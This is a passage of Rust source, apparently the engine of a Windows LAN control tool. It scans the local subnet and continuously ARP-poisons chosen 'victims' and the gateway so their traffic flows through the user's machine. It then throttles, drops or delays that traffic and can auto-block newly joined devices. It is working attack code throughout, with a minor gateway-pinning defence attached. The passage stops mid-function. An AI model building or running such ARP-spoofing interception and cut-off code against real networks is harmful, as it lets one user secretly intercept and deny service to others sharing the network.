//! The Nephilim engine.
//!
//! Core orchestration subsystem managing:
//! - Local adapter enumeration and active interface binding
//! - Continuous ARP subnet scanning and host discovery
//! - Real-time packet capture, Layer-2 filtering, and packet relay
//! - Token-bucket traffic shaping, rate limiting, and lag injection
//! - Gateway defense with proactive static neighbour table pinning
//!
//! Operates directly via NPF/WinPcap kernel-level packet capture and injection.

use parking_lot::Mutex;
use std::collections::{HashMap, VecDeque};
use std::net::Ipv4Addr;
use std::os::windows::process::CommandExt;
use std::process::Command;
use std::sync::atomic::{AtomicBool, AtomicU64, Ordering};
use std::sync::Arc;
use std::thread;
use std::time::{Duration, Instant, SystemTime, UNIX_EPOCH};

use crate::adapter::{self, Adapter};
use crate::net::{self, Mac};
use crate::pcap::{self, Capture};
use crate::resolver;
use crate::{oui, store};

const CREATE_NO_WINDOW: u32 = 0x0800_0000;

pub const SCAN_BATCH: usize = 30; // 30 addresses probed per scanning tick
const POISON_INTERVAL: Duration = Duration::from_millis(900);
const READER_TIMEOUT_MS: i32 = 50;

// ---------------------------------------------------------------------------
// Public view models (serialized straight to the UI)
// ---------------------------------------------------------------------------

#[derive(Clone, serde::Serialize)]
pub struct Host {
    pub ip: String,
    pub mac: String,
    pub hostname: String,
    pub vendor: String,
    pub kind: String,
    pub online: bool,
    pub last_seen_ms: u64,
    pub is_gateway: bool,
    pub is_self: bool,
    pub rtt_ms: u32,
    pub cut: bool,
    pub speed: u8,
    pub lag_in: u32,
    pub lag_out: u32,
}

#[derive(Clone, serde::Serialize)]
pub struct EngineStatus {
    pub running: bool,
    pub adapter: Option<Adapter>,
    pub gateway_ip: String,
    pub gateway_mac: String,
    pub self_mac: String,
    pub self_ip: String,
    pub host_count: usize,
    pub target_count: usize,
    pub lock_new: bool,
    pub defend: bool,
    pub rx_packets: u64,
    pub tx_packets: u64,
    pub dropped_packets: u64,
    pub throughput_bps: u64,
    pub oui_entries: usize,
    pub error: String,
}

// ---------------------------------------------------------------------------
// Shaper
// ---------------------------------------------------------------------------

/// Token-bucket rate limiter plus directional lag queue for per-host traffic governance.
/// `speed` is a percentage of the adapter's link rate.
struct Shaper {
    speed: u8,
    lag_in_ms: u32,
    lag_out_ms: u32,
    tokens_in: f64,
    tokens_out: f64,
    last_tick: Instant,
    queue_in: VecDeque<(Vec<u8>, Instant)>,
    queue_out: VecDeque<(Vec<u8>, Instant)>,
}

impl Shaper {
    fn new() -> Self {
        Shaper {
            speed: 100,
            lag_in_ms: 0,
            lag_out_ms: 0,
            tokens_in: 0.0,
            tokens_out: 0.0,
            last_tick: Instant::now(),
            queue_in: VecDeque::new(),
            queue_out: VecDeque::new(),
        }
    }

    /// Refill both buckets from elapsed time. `link_bps` is the assumed ceiling.
    fn refill(&mut self, link_bps: u64) {
        let now = Instant::now();
        let dt = now.duration_since(self.last_tick).as_secs_f64();
        self.last_tick = now;

        let bytes_per_sec = (link_bps as f64 / 8.0) * (self.speed as f64 / 100.0);
        let credit = bytes_per_sec * dt;
        // Allow at most one 100 ms burst so the shaper reacts quickly.
        let burst = bytes_per_sec * 0.1;

        self.tokens_in = (self.tokens_in + credit).min(burst.max(2048.0));
        self.tokens_out = (self.tokens_out + credit).min(burst.max(2048.0));
    }

    fn admit(&mut self, len: usize, inbound: bool) -> bool {
        let bucket = if inbound {
            &mut self.tokens_in
        } else {
            &mut self.tokens_out
        };
        if *bucket >= len as f64 {
            *bucket -= len as f64;
            true
        } else {
            false
        }
    }
}

/// Per-target control state.
struct Target {
    ip: String,
    shaper: Shaper,
    active: bool,
}

// ---------------------------------------------------------------------------
// Engine
// ---------------------------------------------------------------------------

pub struct Engine {
    inner: Mutex<Inner>,
    capture: Mutex<Option<Arc<Capture>>>,
    reader_running: AtomicBool,
    poison_running: AtomicBool,
    rx: AtomicU64,
    tx: AtomicU64,
    dropped: AtomicU64,
}

struct Inner {
    adapter: Option<Adapter>,
    adapters: Vec<Adapter>,
    hosts: HashMap<String, Host>,
    targets: HashMap<String, Target>,
    self_mac: Mac,
    self_ip: Ipv4Addr,
    gateway_ip: Ipv4Addr,
    gateway_mac: Mac,
    gateway_mac_known: bool,
    lock_new: bool,
    defend: bool,
    scan_cursor: u32,
    scan_active: bool,
    link_bps: u64,
    error: String,
    started_at: Option<Instant>,
    known_before_lock: std::collections::HashSet<String>,
    bytes_window: u64,
    window_start: Instant,
    throughput: u64,
    /// Next background reverse-DNS sweep.
    next_name_sweep: Instant,
    /// Servers for PTR queries, best first.
    dns_servers: Vec<Ipv4Addr>,
}

impl Engine {
    pub fn new() -> Arc<Engine> {
        Arc::new(Engine {
            inner: Mutex::new(Inner {
                adapter: None,
                adapters: Vec::new(),
                hosts: HashMap::new(),
                targets: HashMap::new(),
                self_mac: [0u8; 6],
                self_ip: Ipv4Addr::UNSPECIFIED,
                gateway_ip: Ipv4Addr::UNSPECIFIED,
                gateway_mac: [0u8; 6],
                gateway_mac_known: false,
                lock_new: false,
                defend: false,
                scan_cursor: 1,
                scan_active: false,
                link_bps: 100_000_000,
                error: String::new(),
                started_at: None,
                known_before_lock: Default::default(),
                bytes_window: 0,
                window_start: Instant::now(),
                throughput: 0,
                next_name_sweep: Instant::now(),
                dns_servers: Vec::new(),
            }),
            capture: Mutex::new(None),
            reader_running: AtomicBool::new(false),
            poison_running: AtomicBool::new(false),
            rx: AtomicU64::new(0),
            tx: AtomicU64::new(0),
            dropped: AtomicU64::new(0),
        })
    }

    // -- adapter discovery ---------------------------------------------------

    pub fn refresh_adapters(&self) -> Vec<Adapter> {
        let devices = match pcap::api() {
            Ok(api) => api
                .list_devices()
                .unwrap_or_default()
                .into_iter()
                .map(|d| (d.name, d.description))
                .collect::<Vec<_>>(),
            Err(e) => {
                self.inner.lock().error = e;
                Vec::new()
            }
        };

        let adapters = adapter::enumerate(&devices);
        self.inner.lock().adapters = adapters.clone();
        adapters
    }

    pub fn adapters(&self) -> Vec<Adapter> {
        let cached = self.inner.lock().adapters.clone();
        if cached.is_empty() {
            self.refresh_adapters()
        } else {
            cached
        }
    }

    /// Binds the engine to an adapter and opens the capture handle.
    pub fn attach(self: &Arc<Self>, pcap_name: &str) -> Result<(), String> {
        self.detach();

        let adapters = self.adapters();
        let adapter = adapters
            .iter()
            .find(|a| a.pcap_name == pcap_name)
            .cloned()
            .or_else(|| adapters.first().cloned())
            .ok_or_else(|| "No IPv4 adapter found. Connect to a network first.".to_string())?;

        let api = pcap::api()?;
        let cap = api.open(&adapter.pcap_name, 65535, true, READER_TIMEOUT_MS)?;

        // Every frame we craft (ARP, L2 rewrite) assumes an Ethernet link. On a
        // non-Ethernet adapter the header offsets would silently corrupt traffic.
        if cap.datalink() != pcap::DLT_EN10MB {
            return Err(format!(
                "{} is not an Ethernet link (datalink {}). Connect over Wi-Fi or Ethernet.",
                adapter.description,
                cap.datalink()
            ));
        }

        // Keep ARP + all IPv4 so the forwarder sees everything. Older drivers
        // (WinPcap 4.1 on Wi-Fi) reject filters outright; unfiltered capture is
        // slower but correct, so a rejected filter only downgrades, never fails.
        let filter_note = match cap.install_filter("arp or (ip and (udp or tcp or icmp))") {
            Ok(()) => String::new(),
            Err(e) => format!(
                "Adapter filter unavailable ({e}); capturing unfiltered."
            ),
        };

        let self_mac = net::parse_mac(&adapter.mac).unwrap_or([0u8; 6]);
        let self_ip: Ipv4Addr = adapter.ip.parse().unwrap_or(Ipv4Addr::UNSPECIFIED);
        let gw_ip: Ipv4Addr = adapter.gateway.parse().unwrap_or(Ipv4Addr::UNSPECIFIED);

        // Resolve the gateway MAC: prefer the OS cache, fall back to our own probe.
        let gw_mac = adapter::gateway_mac(&adapter.gateway)
            .or_else(|| adapter::resolve_mac_via_ping(&adapter.gateway));

        {
            let mut inner = self.inner.lock();
            inner.adapter = Some(adapter.clone());
            inner.self_mac = self_mac;
            inner.self_ip = self_ip;
            inner.gateway_ip = gw_ip;
            if let Some(m) = gw_mac {
                inner.gateway_mac = m;
                inner.gateway_mac_known = true;
            }
            // Seed the table with ourselves and the gateway.
            inner.hosts.clear();
            inner.targets.clear();
            inner.error = filter_note.clone();
            inner.link_bps = 100_000_000; // assume 100 Mbps until measured
            inner.dns_servers.clear();
            inner.next_name_sweep = Instant::now();
        }

        let arc_cap = Arc::new(cap);
        *self.capture.lock() = Some(arc_cap.clone());
        self.reader_running.store(true, Ordering::SeqCst);
        self.poison_running.store(true, Ordering::SeqCst);

        self.seed_self_and_gateway();
        self.spawn_reader(arc_cap);
        self.spawn_poisoner();
        self.spawn_scanner();

        store::log_event("attach", "", &adapter.ip, &adapter.description);
        Ok(())
    }

    fn seed_self_and_gateway(&self) {
        let mut inner = self.inner.lock();
        if inner.self_mac != [0u8; 6] {
            let ip = inner.self_ip.to_string();
            let mac = net::mac_to_string(&inner.self_mac);
            let vendor = oui::vendor_for_oui(&net::oui_key(&inner.self_mac))
                .unwrap_or("This device")
                .to_string();
            inner.hosts.insert(
                mac.clone(),
                Host {
                    ip,
                    mac: mac.clone(),
                    hostname: local_hostname(),
                    vendor,
                    kind: "computer".into(),
                    online: true,
                    last_seen_ms: now_ms(),
                    is_gateway: false,
                    is_self: true,
                    rtt_ms: 0,
                    cut: false,
                    speed: 100,
                    lag_in: 0,
                    lag_out: 0,
                },
            );
        }

        if inner.gateway_mac_known {
            let ip = inner.gateway_ip.to_string();
            let mac = net::mac_to_string(&inner.gateway_mac);
            let vendor = oui::vendor_for_oui(&net::oui_key(&inner.gateway_mac))
                .unwrap_or("Gateway")
                .to_string();
            inner.hosts.insert(
                mac.clone(),
                Host {
                    ip,
                    mac: mac.clone(),
                    hostname: "Gateway".into(),
                    vendor,
                    kind: "router".into(),
                    online: true,
                    last_seen_ms: now_ms(),
                    is_gateway: true,
                    is_self: false,
                    rtt_ms: 1,
                    cut: false,
                    speed: 100,
                    lag_in: 0,
                    lag_out: 0,
                },
            );
        }
    }

    pub fn detach(&self) {
        self.reader_running.store(false, Ordering::SeqCst);
        self.poison_running.store(false, Ordering::SeqCst);

        // Graceful restore: tell every victim the truth before we stop.
        self.restore_all();

        thread::sleep(Duration::from_millis(120));
        *self.capture.lock() = None;

        let mut inner = self.inner.lock();
        inner.adapter = None;
        inner.targets.clear();
        inner.scan_active = false;
        inner.started_at = None;
    }

    pub fn is_attached(&self) -> bool {
        self.capture.lock().is_some()
    }

    // -- background threads --------------------------------------------------

    fn spawn_reader(self: &Arc<Self>, cap: Arc<Capture>) {
        let engine = Arc::clone(self);
        thread::spawn(move || {
            let mut seen: u64 = 0;
            let mut last_kernel_drop: u32 = 0;
            while engine.reader_running.load(Ordering::SeqCst) {
                let frame = cap.next();
                if let Some(frame) = frame {
                    engine.handle_frame(&frame);
                    seen += 1;
                    // Npcap's own backlog drops are frames we never got to
                    // shape; fold them into the same counter so the UI tells
                    // the truth about loss.
                    if seen % 250 == 0 {
                        if let Some(st) = cap.stats() {
                            let delta = st.ps_drop.saturating_sub(last_kernel_drop);
                            last_kernel_drop = st.ps_drop;
                            if delta > 0 {
                                engine.dropped.fetch_add(delta as u64, Ordering::Relaxed);
                            }
                        }
                    }
                } else {
                    engine.flush_queues(&cap);
                }
            }
        });
    }

    fn spawn_poisoner(self: &Arc<Self>) {
        let engine = Arc::clone(self);
        thread::spawn(move || {
            while engine.poison_running.load(Ordering::SeqCst) {
                engine.poison_round();
                thread::sleep(POISON_INTERVAL);
            }
        });
    }

    /// Continuous ARP sweep across the subnet in batches of 30 addresses.
    fn spawn_scanner(self: &Arc<Self>) {
        let engine = Arc::clone(self);
        thread::spawn(move || {
            let mut tick: u64 = 0;
            while engine.poison_running.load(Ordering::SeqCst) {
                // A full /24 sweep takes ~9 rounds at 30 per round.
                if tick % 3 == 0 {
                    engine.scan_round();
                }
                // mDNS + NetBIOS probes are cheaper; send them less often.
                if tick % 30 == 0 {
                    engine.probe_services();
                }
                // Names arrive a moment after a host first answers ARP.
                if tick % 5 == 4 {
                    engine.resolve_names();
                }
                if tick % 10 == 0 {
                    engine.refresh_gateway_mac();
                }
                engine.prune_offline();
                tick = tick.wrapping_add(1);
                thread::sleep(Duration::from_millis(700));
            }
        });
    }

    // -- scanning ------------------------------------------------------------

    fn scan_round(&self) {
        let Some(cap) = self.capture.lock().clone() else {
            return;
        };

        let (self_mac, self_ip, prefix) = {
            let inner = self.inner.lock();
            let prefix = inner.adapter.as_ref().map(|a| a.prefix).unwrap_or(24);
            (inner.self_mac, inner.self_ip, prefix)
        };
        if self_ip.is_unspecified() || self_mac == [0u8; 6] {
            return;
        }

        let host_bits = 32u32.saturating_sub(prefix as u32).min(16);
        let host_count = 1u32 << host_bits;
        let network = u32::from(self_ip) & !(host_count - 1);

        let mut inner = self.inner.lock();
        let start = inner.scan_cursor.max(1);
        let mut sent = 0usize;

        for i in 0..SCAN_BATCH as u32 {
            let host = (start + i) % host_count;
            if host == 0 {
                continue; // network address
            }
            let target_ip = Ipv4Addr::from(network | host);
            if target_ip == self_ip {
                continue;
            }
            let frame = net::arp_request(self_mac, self_ip, target_ip);
            if cap.send(&frame).is_ok() {
                sent += 1;
            }
        }

        inner.scan_cursor = (start + SCAN_BATCH as u32) % host_count.max(1);
        inner.scan_active = true;
        drop(inner);
        self.tx.fetch_add(sent as u64, Ordering::Relaxed);
    }

    /// Subnet service discovery via mDNS and NetBIOS node status queries.
    fn probe_services(&self) {
        let Some(cap) = self.capture.lock().clone() else {
            return;
        };
        let (self_mac, self_ip) = {
            let inner = self.inner.lock();
            (inner.self_mac, inner.self_ip)
        };

        let _ = cap.send(&net::mdns_query(self_mac, self_ip));

        // NetBIOS is per-host on a real LAN. Only subnets small enough to be a
        // home network are swept; a /16 would mean 65k UDP packets per round.
        let bits = 32u32.saturating_sub(
            self.inner
                .lock()
                .adapter
                .as_ref()
                .map(|a| a.prefix as u32)
                .unwrap_or(24),
        );
        if bits <= 10 {
            let network = u32::from(self_ip) & !((1u32 << bits) - 1);
            let hosts = (1u32 << bits).min(256);
            let mut sent = 0usize;
            for host in 1..hosts {
                let target = Ipv4Addr::from(network | host);
                if target == self_ip {
                    continue;
                }
                if cap
                    .send(&net::netbios_query(self_mac, self_ip, target, "*"))
                    .is_ok()
                {
                    sent += 1;
                }
            }
            self.tx.fetch_add(sent as u64 + 1, Ordering::Relaxed);
        } else {
            self.tx.fetch_add(1, Ordering::Relaxed);
        }
    }

    /// Fills in hostnames from the router's DNS (PTR records).
    ///
    /// Phones randomize their MAC and ignore NetBIOS, so the DHCP lease name
    /// published by the gateway's resolver is usually the only name that
    /// exists. Runs off the engine lock: a slow DNS server must never stall
    /// packet routing.
    fn resolve_names(&self) {
        let (ips, servers) = {
            let mut inner = self.inner.lock();
            if inner.next_name_sweep > Instant::now() {
                return;
            }
            if inner.dns_servers.is_empty() {
                inner.dns_servers = resolver::system_servers(inner.gateway_ip);
            }
            if inner.dns_servers.is_empty() {
                return;
            }
            let servers = inner.dns_servers.clone();

            // Only hosts we have seen and whose name is still unknown, capped so
            // one sweep stays cheap on a /16.
            let ips: Vec<Ipv4Addr> = inner
                .hosts
                .values()
                .filter(|h| !h.is_self && h.hostname.is_empty())
                .filter_map(|h| h.ip.parse::<Ipv4Addr>().ok())
                .take(128)
                .collect();

            if ips.is_empty() {
                inner.next_name_sweep = Instant::now() + Duration::from_secs(30);
                return;
            }
            // Back off while a sweep is in flight, then a slower steady state.
            inner.next_name_sweep = Instant::now() + Duration::from_secs(15);
            (ips, servers)
        };

        let names = resolver::resolve_many(&ips, &servers);
        if !names.is_empty() {
            let mut inner = self.inner.lock();
            for (ip, name) in names {
                let ip_str = ip.to_string();
                let Some(mac) = inner
                    .hosts
                    .values()
                    .find(|h| h.ip == ip_str && !h.is_self)
                    .map(|h| h.mac.clone())
                else {
                    continue;
                };
                if let Some(h) = inner.hosts.get_mut(&mac) {
                    if h.hostname.is_empty() {
                        h.hostname = name.clone();
                    }
                    // The name often identifies the brand when the MAC is random.
                    if h.vendor == "Unknown" || h.vendor.is_empty() {
                        if let Some(m) = net::parse_mac(&mac) {
                            if let Some(v) = oui::vendor_for(&m, &h.hostname) {
                                let kind = oui::device_kind(&v).to_string();
                                h.vendor = v;
                                if h.kind == "device" {
                                    h.kind = kind;
                                }
                            }
                        }
                    }
                }
                store::remember_hostname(&mac, &name);
            }
        }

        // Catch-up pass: ensure any host with a hostname has its vendor derived.
        let mut inner = self.inner.lock();
        for h in inner.hosts.values_mut() {
            if !h.hostname.is_empty() && (h.vendor == "Unknown" || h.vendor.is_empty()) {
                if let Some(m) = net::parse_mac(&h.mac) {
                    if let Some(v) = oui::vendor_for(&m, &h.hostname) {
                        let kind = oui::device_kind(&v).to_string();
                        h.vendor = v;
                        if h.kind == "device" {
                            h.kind = kind;
                        }
                    }
                }
            }
        }
    }

    fn refresh_gateway_mac(&self) {
        let (gw_ip, need) = {
            let inner = self.inner.lock();
            (
                inner.gateway_ip,
                !inner.gateway_mac_known || inner.gateway_mac == [0u8; 6],
            )
        };
        if gw_ip.is_unspecified() {
            return;
        }
        let Some(mac) = adapter::gateway_mac(&gw_ip.to_string()) else {
            return;
        };
        if net::is_zero(&mac) {
            return;
        }

        let mut inner = self.inner.lock();
        // Defender: the gateway MAC is pinned the first time it is learned and
        // never silently replaced by a different one -- that is precisely the
        // ARP-poisoning attack this feature defends against.
        if inner.defend && inner.gateway_mac_known && inner.gateway_mac != mac {
            let pinned = net::mac_to_string(&inner.gateway_mac);
            drop(inner);
            store::log_event("defend", &net::mac_to_string(&mac), &gw_ip.to_string(), &pinned);
            return;
        }
        if need || inner.gateway_mac != mac {
            inner.gateway_mac = mac;
            inner.gateway_mac_known = true;
        }
    }

    fn prune_offline(&self) {
        let now = now_ms();
        let mut inner = self.inner.lock();
        for h in inner.hosts.values_mut() {
            if h.is_self {
                continue;
            }
            if now.saturating_sub(h.last_seen_ms) > 45_000 {
                h.online = false;
            }
        }
    }

    // -- frame handling ------------------------------------------------------

    fn handle_frame(self: &Arc<Self>, frame: &[u8]) {
        let Some(eth) = net::parse_eth(frame) else {
            return;
        };
        self.rx.fetch_add(1, Ordering::Relaxed);
        {
            let mut inner = self.inner.lock();
            inner.bytes_window += frame.len() as u64;
        }

        // Our own injected frames come back through the capture loop; ignoring
        // them by source MAC prevents feedback loops.
        let self_mac = self.inner.lock().self_mac;
        if eth.src == self_mac {
            return;
        }

        match eth.ethertype {
            net::ETHERTYPE_ARP => {
                if let Some(arp) = net::parse_arp(&frame[eth.payload_offset..]) {
                    self.learn_arp(&arp, &eth);
                    // The sweep reply also gives us the L2 address for a host
                    // we may need to forward to.
                }
            }
            net::ETHERTYPE_IPV4 => {
                let payload = &frame[eth.payload_offset..];
                let Some(ip) = net::parse_ipv4(payload) else {
                    return;
                };
                // The IP total length is authoritative; anything past it is
                // Ethernet padding and must not be parsed as a UDP datagram.
                let end = ip.total_len.min(payload.len()).max(ip.header_len);
                let payload = &payload[..end];
                if ip.proto == 17 {
                    self.inspect_udp(&payload[ip.header_len..], &eth, &ip);
                }
                self.route_frame(frame, &eth, &ip);
            }
            _ => {}
        }
    }

    fn learn_arp(&self, arp: &net::ArpView, eth: &net::EthView) {
        if net::is_zero(&arp.sender_mac) || !net::is_unicast(&arp.sender_mac) {
            return;
        }
        if arp.sender_ip.is_unspecified() || arp.sender_ip.is_loopback() {
            return;
        }
        // Ignore frames spoofing our own address.
        let (self_ip, self_mac) = {
            let inner = self.inner.lock();
            (inner.self_ip, inner.self_mac)
        };
        if arp.sender_mac == self_mac || arp.sender_ip == self_ip {
            return;
        }

        let ip_str = arp.sender_ip.to_string();
        let mac_str = net::mac_to_string(&arp.sender_mac);

        // Gateway discovery: first ARP from the gateway IP wins.
        {
            let mut inner = self.inner.lock();
            if arp.sender_ip == inner.gateway_ip && inner.gateway_mac != arp.sender_mac {
                let pinned = inner.gateway_mac_known && inner.defend;
                if !pinned {
                    inner.gateway_mac = arp.sender_mac;
                    inner.gateway_mac_known = true;
                }
            }
        }

        self.touch_host(&ip_str, &mac_str, 0);
        let _ = eth;
    }

    fn inspect_udp(self: &Arc<Self>, udp_payload: &[u8], eth: &net::EthView, ip: &net::IpView) {
        let Some(udp) = net::parse_udp(udp_payload) else {
            return;
        };

        match (udp.src_port, udp.dst_port) {
            (67, 68) | (68, 67) => {
                if let Some((hostname, vendor_hint)) = net::parse_dhcp_hostname(udp.payload) {
                    let mac = net::mac_to_string(&eth.src);
                    let ip_str = ip.src.to_string();
                    if let Some(name) = hostname {
                        self.set_hostname(&ip_str, &mac, &name);
                    }
                    if let Some(v) = vendor_hint {
                        let mut inner = self.inner.lock();
                        if let Some(h) = inner.hosts.get_mut(&mac) {
                            if h.vendor.is_empty() || h.vendor == "Unknown" {
                                h.vendor = v;
                            }
                        }
                    }
                }
            }
            (5353, _) | (_, 5353) => {
                // A device's own answer carries its announced name and its
                // address; queries are noise.
                if udp.src_port == 5353 {
                    if let Some(names) = net::parse_dns_a_records(udp.payload) {
                        if let Some(name) = names.first().map(|n| net::tidy_hostname(n)) {
                            if !name.is_empty() && !name.eq_ignore_ascii_case("services") {
                                let mac = net::mac_to_string(&eth.src);
                                self.set_hostname(&ip.src.to_string(), &mac, &name);
                            }
                        }
                    }
                }
            }
            (137, _) | (_, 137) => {
                // NetBIOS node-status responses: the Windows/Samba name source.
                if udp.src_port == 137 {
                    if let Some(name) = net::parse_netbios_name(udp.payload) {
                        let mac = net::mac_to_string(&eth.src);
                        self.set_hostname(&ip.src.to_string(), &mac, &name);
                    }
                }
            }
            _ => {}
        }
    }

    /// The user-space NAT: rewrite L2 and re-inject. This is where the token
    /// bucket decides whether a frame continues or is dropped.
    fn route_frame(self: &Arc<Self>, frame: &[u8], eth: &net::EthView, ip: &net::IpView) {
        let Some(cap) = self.capture.lock().clone() else {
            return;
        };

        // A promiscuous capture sees traffic between two other hosts. Only
        // frames aimed at this machine (or group traffic) are ours to forward.
        let self_mac_now = self.inner.lock().self_mac;
        if eth.dst != self_mac_now && !net::is_group(&eth.dst) {
            return;
        }

        let (
            self_mac,
            gw_mac,
            gw_known,
            outbound_target,
            forward,
            drop_it,
        ) = {
            let mut inner = self.inner.lock();
            let link_bps = inner.link_bps;
            let src_mac = net::mac_to_string(&eth.src);
            let dst_ip = ip.dst.to_string();

            let mut outbound_target: Option<String> = None;
            let mut forward = false;
            let mut drop_it = false;

            if let Some(target) = inner.targets.get_mut(&src_mac) {
                if target.active {
                    // Victim -> us -> gateway
                    target.shaper.refill(link_bps);
                    if target.shaper.speed == 0 {
                        drop_it = true;
                    } else if target.shaper.admit(frame.len(), false) {
                        forward = true;
                    } else {
                        drop_it = true;
                    }
                    outbound_target = Some(src_mac.clone());
                }
            }

            if !forward && !drop_it {
                // Gateway (or any host) -> victim
                let victim_mac = inner
                    .hosts
                    .values()
                    .find(|h| h.ip == dst_ip)
                    .map(|h| h.mac.clone());
                if let Some(vmac) = victim_mac {
                    if let Some(target) = inner.targets.get_mut(&vmac) {
                        if target.active {
                            target.shaper.refill(link_bps);
                            if target.shaper.speed == 0 {
                                drop_it = true;
                            } else if target.shaper.admit(frame.len(), true) {
                                forward = true;
                                outbound_target = Some(vmac);
                            } else {
                                drop_it = true;
                            }
                        }
                    }
                }
            }

            (
                inner.self_mac,
                inner.gateway_mac,
                inner.gateway_mac_known,
                outbound_target,
                forward,
                drop_it,
            )
        };

        let Some(victim_key) = outbound_target else {
            return;
        };

        if drop_it {
            self.dropped.fetch_add(1, Ordering::Relaxed);
            return;
        }
        if !forward {
            return;
        }

        // Determine the destination MAC for the rewritten frame.
        let src_is_victim = victim_key.eq_ignore_ascii_case(&net::mac_to_string(&eth.src));
        let mut out = frame.to_vec();

        if src_is_victim {
            // Outbound: to the gateway (we are the L2 next hop).
            if !gw_known {
                self.dropped.fetch_add(1, Ordering::Relaxed);
                return;
            }
            net::rewrite_eth(&mut out, gw_mac, self_mac);
        } else {
            // Inbound: to the victim.
            let Some(vmac) = net::parse_mac(&victim_key) else {
                return;
            };
            net::rewrite_eth(&mut out, vmac, self_mac);

            // Lag switch: hold the frame briefly before release.
            let lag = {
                let inner = self.inner.lock();
                inner
                    .targets
                    .get(&victim_key)
                    .map(|t| t.shaper.lag_in_ms)
                    .unwrap_or(0)
            };
            if lag > 0 {
                let mut inner = self.inner.lock();
                if let Some(t) = inner.targets.get_mut(&victim_key) {
                    let deadline = Instant::now() + Duration::from_millis(lag as u64);
                    t.shaper.queue_in.push_back((out, deadline));
                    drop(inner);
                    return;
                }
            }
        }

        // Outbound lag.
        if src_is_victim {
            let lag = {
                let inner = self.inner.lock();
                inner
                    .targets
                    .get(&victim_key)
                    .map(|t| t.shaper.lag_out_ms)
                    .unwrap_or(0)
            };
            if lag > 0 {
                let mut inner = self.inner.lock();
                if let Some(t) = inner.targets.get_mut(&victim_key) {
                    let deadline = Instant::now() + Duration::from_millis(lag as u64);
                    t.shaper.queue_out.push_back((out, deadline));
                    drop(inner);
                    return;
                }
            }
        }

        if cap.send(&out).is_ok() {
            self.tx.fetch_add(1, Ordering::Relaxed);
        }
    }

    /// Releases frames whose lag deadline has passed.
    fn flush_queues(&self, cap: &Arc<Capture>) {
        let now = Instant::now();
        let mut due: Vec<Vec<u8>> = Vec::new();
        {
            let mut inner = self.inner.lock();
            for target in inner.targets.values_mut() {
                while let Some((_, deadline)) = target.shaper.queue_in.front() {
                    if *deadline <= now {
                        if let Some((f, _)) = target.shaper.queue_in.pop_front() {
                            due.push(f);
                        }
                    } else {
                        break;
                    }
                }
                while let Some((_, deadline)) = target.shaper.queue_out.front() {
                    if *deadline <= now {
                        if let Some((f, _)) = target.shaper.queue_out.pop_front() {
                            due.push(f);
                        }
                    } else {
                        break;
                    }
                }
                // Bound the queues so a long outage cannot exhaust memory.
                while target.shaper.queue_in.len() > 4096 {
                    target.shaper.queue_in.pop_front();
                }
                while target.shaper.queue_out.len() > 4096 {
                    target.shaper.queue_out.pop_front();
                }
            }
        }
        for f in due {
            if cap.send(&f).is_ok() {
                self.tx.fetch_add(1, Ordering::Relaxed);
            }
        }
    }

    // -- poisoning -----------------------------------------------------------

    /// One poison round for every active target, in both directions.
    fn poison_round(&self) {
        let Some(cap) = self.capture.lock().clone() else {
            return;
        };
        let (gw_ip, gw_mac, gw_known, self_mac) = {
            let inner = self.inner.lock();
            (inner.gateway_ip, inner.gateway_mac, inner.gateway_mac_known, inner.self_mac)
        };
        if !gw_known || gw_ip.is_unspecified() {
            return;
        }

        let targets: Vec<(String, String)> = {
            let inner = self.inner.lock();
            inner
                .targets
                .iter()
                .filter(|(_, t)| t.active)
                .map(|(mac, t)| (t.ip.clone(), mac.clone()))
                .collect()
        };

        for (ip, mac) in targets {
            let Some(vmac) = net::parse_mac(&mac) else {
                continue;
            };
            let Ok(vip) = ip.parse::<Ipv4Addr>() else {
                continue;
            };
            if vip.is_unspecified() || vmac == [0u8; 6] {
                continue;
            }

            // victim: "gateway is at my MAC"
            let to_victim = net::arp_poison(self_mac, gw_ip, vmac, vip);
            // gateway: "victim is at my MAC"
            let to_gateway = net::arp_poison(self_mac, vip, gw_mac, gw_ip);

            let _ = cap.send(&to_victim);
            let _ = cap.send(&to_gateway);
            self.tx.fetch_add(2, Ordering::Relaxed);
        }
    }

    /// Best-effort un-poison so the victim regains normal connectivity.
    fn restore_all(&self) {
        let Some(cap) = self.capture.lock().clone() else {
            return;
        };
        let (gw_ip, gw_mac, gw_known, targets) = {
            let inner = self.inner.lock();
            let targets: Vec<(String, String)> = inner
                .targets
                .iter()
                .filter(|(_, t)| t.active)
                .map(|(mac, t)| (t.ip.clone(), mac.clone()))
                .collect();
            (inner.gateway_ip, inner.gateway_mac, inner.gateway_mac_known, targets)
        };
        if !gw_known {
            return;
        }

        for (ip, mac) in targets {
            let Some(vmac) = net::parse_mac(&mac) else {
                continue;
            };
            let Ok(vip) = ip.parse::<Ipv4Addr>() else {
                continue;
            };
            for _ in 0..3 {
                let _ = cap.send(&net::arp_restore(gw_mac, gw_ip, vmac, vip));
                let _ = cap.send(&net::arp_restore(vmac, vip, gw_mac, gw_ip));
            }
        }
    }

    // -- host table ----------------------------------------------------------

    fn touch_host(&self, ip: &str, mac: &str, rtt: u32) {
        let mut inner = self.inner.lock();

        let is_new = !inner.hosts.contains_key(mac);
        if is_new {
            inner.next_name_sweep = Instant::now();
            let parsed = net::parse_mac(mac);
            let hostname = store::cached_hostname(mac).unwrap_or_default();

            // A randomized MAC has no manufacturer anywhere, so the hostname a
            // device announced is the strongest evidence available.
            let vendor = parsed
                .and_then(|m| oui::vendor_for(&m, &hostname))
                .unwrap_or_else(|| "Unknown".to_string());

            let kind = if vendor == "Unknown" {
                "device"
            } else {
                oui::device_kind(&vendor)
            };

            let is_gateway = ip == inner.gateway_ip.to_string();
            let is_self = mac.eq_ignore_ascii_case(&net::mac_to_string(&inner.self_mac));

            inner.hosts.insert(
                mac.to_string(),
                Host {
                    ip: ip.to_string(),
                    mac: mac.to_string(),
                    hostname,
                    vendor,
                    kind: kind.to_string(),
                    online: true,
                    last_seen_ms: now_ms(),
                    is_gateway,
                    is_self,
                    rtt_ms: rtt,
                    cut: false,
                    speed: 100,
                    lag_in: 0,
                    lag_out: 0,
                },
            );

            // Lock-new-users: automatically isolate any newly detected host
            // that joins the network while the lock policy is active.
            if inner.lock_new && !inner.known_before_lock.contains(mac) {
                let ip_owned = ip.to_string();
                let mac_owned = mac.to_string();
                inner.targets.insert(
                    mac_owned.clone(),
                    Target {
                        ip: ip_owned.clone(),
                        shaper: {
                            let mut s = Shaper::new();
                            s.speed = 0;
                            s
                        },
                        active: true,
                    },
                );
                drop(inner);
                store::log_event("lock_new", &mac_owned, &ip_owned, "blocked on join");
                return;
            }
        } else {
            if let Some(h) = inner.hosts.get_mut(mac) {
                h.online = true;
